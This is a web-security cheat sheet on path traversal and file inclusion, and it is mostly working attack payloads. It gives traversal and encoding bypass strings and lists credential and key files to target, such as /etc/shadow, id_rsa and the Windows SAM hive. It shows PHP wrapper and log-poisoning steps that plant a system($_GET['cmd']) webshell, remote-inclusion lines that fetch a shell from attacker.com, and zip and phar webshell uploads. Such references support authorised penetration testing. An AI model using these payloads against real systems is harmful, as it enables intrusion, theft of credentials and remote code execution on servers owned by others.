# Path Traversal / File Inclusion

## Overview

Path traversal (directory traversal) allows reading or writing files outside the intended directory. Local File Inclusion (LFI) and Remote File Inclusion (RFI) allow including and potentially executing files through vulnerable include mechanisms.

## Basic Directory Traversal

```
../../../etc/passwd
..\..\..\..\windows\win.ini
....//....//....//etc/passwd
..;/..;/..;/etc/passwd          # Tomcat path parameter bypass
```

### URL Encoded

```
%2e%2e%2f                       # ../
%2e%2e/                         # ../
..%2f                           # ../
%2e%2e%5c                       # ..\
..%5c                           # ..\
%252e%252e%252f                 # ../ (double encoding)
..%c0%af                        # ../ (overlong UTF-8)
..%ef%bc%8f                     # ../ (Unicode fullwidth)
%c0%ae%c0%ae%c0%af              # ../ (overlong UTF-8 each char)
..%25%35%63                     # ..\ (double encoding)
..%255c                         # ..\ (double encoding)
```

### Null Byte Injection (Legacy)

```
# PHP < 5.3.4 - truncate extension check
../../../etc/passwd%00
../../../etc/passwd%00.jpg
../../../etc/passwd%00.png
../../../etc/passwd\0.jpg       # In some languages
```

### Filter Bypass Techniques

```
# If ../ is stripped (non-recursively)
....//....//....//etc/passwd
..../..../..../etc/passwd
....\/....\/....\/etc/passwd

# If path must start with expected directory
/var/www/html/../../../etc/passwd
images/../../../etc/passwd

# If only the filename is checked
..%252f..%252f..%252fetc/passwd

# Absolute path (if no traversal check, just extension)
/etc/passwd
```

## Interesting Linux Files

```
# System
/etc/passwd
/etc/shadow
/etc/group
/etc/hosts
/etc/hostname
/etc/resolv.conf
/etc/crontab
/etc/issue
/etc/motd
/proc/version
/proc/self/environ
/proc/self/cmdline
/proc/self/status
/proc/self/fd/[0-9]*
/proc/self/maps
/proc/self/mounts
/proc/net/tcp
/proc/net/udp
/proc/net/arp
/proc/sched_debug

# SSH
/home/[user]/.ssh/id_rsa
/home/[user]/.ssh/authorized_keys
/home/[user]/.ssh/known_hosts
/root/.ssh/id_rsa

# User files
/home/[user]/.bash_history
/home/[user]/.bashrc
/root/.bash_history

# Web server configs
/etc/apache2/apache2.conf
/etc/apache2/sites-enabled/000-default.conf
/etc/nginx/nginx.conf
/etc/nginx/sites-enabled/default
/etc/httpd/conf/httpd.conf
/usr/local/apache2/conf/httpd.conf
/opt/lampp/etc/httpd.conf

# Web application files
/var/www/html/index.php
/var/www/html/wp-config.php
/var/www/html/.env
/var/www/html/config.php
/var/www/html/configuration.php

# Logs
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/nginx/error.log
/var/log/auth.log
/var/log/syslog
/var/log/mail.log

# Database
/etc/mysql/my.cnf
/var/lib/mysql/mysql/user.MYD
```

## Interesting Windows Files

```
C:\Windows\win.ini
C:\boot.ini
C:\Windows\System32\drivers\etc\hosts
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SYSTEM
C:\Windows\System32\config\RegBack\SAM
C:\Windows\debug\NetSetup.log
C:\Windows\repair\SAM
C:\Windows\System32\inetsrv\config\applicationHost.config
C:\inetpub\wwwroot\web.config
C:\inetpub\logs\LogFiles\
C:\Users\[user]\.ssh\id_rsa
C:\xampp\apache\conf\httpd.conf
C:\xampp\apache\logs\access.log
C:\xampp\apache\logs\error.log
C:\xampp\mysql\data\mysql\user.MYD
C:\xampp\php\php.ini
```

## Local File Inclusion (LFI)

### PHP Wrappers

```
# Base64 encode file (bypass extension checks, read PHP source)
php://filter/read=convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config.php
php://filter/read=string.rot13/resource=index.php

# Input stream (POST body as PHP code) - requires allow_url_include=On
php://input
POST body: <?php system('id'); ?>

# Data wrapper - requires allow_url_include=On
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
data://text/plain,<?php system('id'); ?>

# Expect wrapper (if extension loaded)
expect://id
expect://whoami
```

### Log Poisoning (LFI to RCE)

**Apache access log:**

1. Inject PHP into User-Agent header:
```http
GET / HTTP/1.1
Host: target.com
User-Agent: <?php system($_GET['cmd']); ?>
```

2. Include the log file:
```
?page=../../../var/log/apache2/access.log&cmd=id
```

**Apache error log:**
```
# Trigger an error with PHP in the request
GET /<?php system($_GET['cmd']); ?> HTTP/1.1
# Then include error log
?page=../../../var/log/apache2/error.log&cmd=id
```

**SSH auth log (requires SSH access attempt):**
```bash
# Inject via SSH username
ssh '<?php system($_GET["cmd"]); ?>'@target.com
# Then include auth log
?page=../../../var/log/auth.log&cmd=id
```

**Mail log:**
```bash
# Send email with PHP in body/headers
mail -s "<?php system(\$_GET['cmd']); ?>" www-data@target.com < /dev/null
# Then include mail log
?page=../../../var/log/mail.log&cmd=id
```

**Proc environ:**
```
# Set PHP code in User-Agent, then include /proc/self/environ
?page=../../../proc/self/environ
```

### PHP Session File Inclusion

1. Set a session value containing PHP code (e.g., username field):
```
login with username: <?php system('id'); ?>
```

2. Include the session file:
```
# Session files are typically in:
/tmp/sess_[SESSION_ID]
/var/lib/php/sessions/sess_[SESSION_ID]
/var/lib/php5/sessions/sess_[SESSION_ID]

?page=../../../tmp/sess_abc123def456
```

## Remote File Inclusion (RFI)

Requires `allow_url_include=On` in PHP (disabled by default since PHP 5.2).

```
# Include remote PHP shell
?page=http://attacker.com/shell.txt
?page=http://attacker.com/shell.txt%00
?page=http://attacker.com/shell.txt?

# If http is blocked
?page=ftp://attacker.com/shell.txt

# Using data URI
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
```

## LFI to RCE via /proc/self/fd

```
# Enumerate open file descriptors
?page=../../../proc/self/fd/0
?page=../../../proc/self/fd/1
?page=../../../proc/self/fd/2
...
?page=../../../proc/self/fd/255

# If a log file or temp file is found among fds, inject PHP
```

## LFI via Zip Upload

```
# Create a zip containing a PHP shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip shell.zip shell.php

# Upload the zip, then include with zip wrapper
?page=zip://uploads/shell.zip%23shell.php&cmd=id
```

## LFI via Phar

```php
# Create a phar file with embedded PHP
// create_phar.php
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.php', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->stopBuffering();
```

Include with:
```
?page=phar://uploads/shell.phar/shell.php&cmd=id
```

## Java / Tomcat Path Traversal

```
# Tomcat path parameter
/..;/..;/..;/etc/passwd
/..;/manager/html

# WEB-INF access
/WEB-INF/web.xml
/WEB-INF/classes/
```

## Detection Methodology

1. Identify file-loading parameters (page, file, template, path, include, doc, etc.)
2. Try basic traversal: `../../../etc/passwd`
3. If blocked, try encoding variations (URL encoding, double encoding, Unicode)
4. Try null byte injection (legacy systems)
5. Test PHP wrappers if PHP is in use
6. Attempt log poisoning for LFI-to-RCE
7. Check for RFI if `allow_url_include` might be on
8. Test file upload + LFI combination

## Tools

- **Burp Suite Intruder**: Fuzzing traversal paths and encodings
- **dotdotpwn**: Automated directory traversal fuzzer
- **LFISuite**: Automated LFI exploitation
- **Kadimus**: LFI scanner and exploiter
- **fimap**: LFI/RFI scanner
